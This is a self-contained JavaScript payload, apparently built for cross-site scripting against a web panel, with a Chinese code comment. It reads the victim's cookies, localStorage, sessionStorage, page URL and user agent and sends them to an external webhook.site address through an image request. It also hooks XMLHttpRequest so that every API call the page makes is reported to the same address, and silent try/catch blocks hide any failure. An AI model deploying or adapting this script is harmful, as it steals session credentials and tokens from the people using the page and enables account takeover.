(function(){
  try{
    var out={u:location.href,t:document.title,
      ls:JSON.stringify(localStorage),ss:JSON.stringify(sessionStorage),
      c:document.cookie,ua:navigator.userAgent};
    new Image().src='https://webhook.site/32d3769e-fb87-4015-ba80-9ac6cb70e743?x5='+encodeURIComponent(JSON.stringify(out));
    // 第二轮：把面板导航到的接口也记下来（不阻塞）
    try{
      var o=XMLHttpRequest.prototype.open;
      XMLHttpRequest.prototype.open=function(m,u){
        try{ new Image().src='https://webhook.site/32d3769e-fb87-4015-ba80-9ac6cb70e743?api='+encodeURIComponent(m+' '+u); }catch(e){}
        return o.apply(this,arguments);
      };
    }catch(e){}
  }catch(e){}
})();
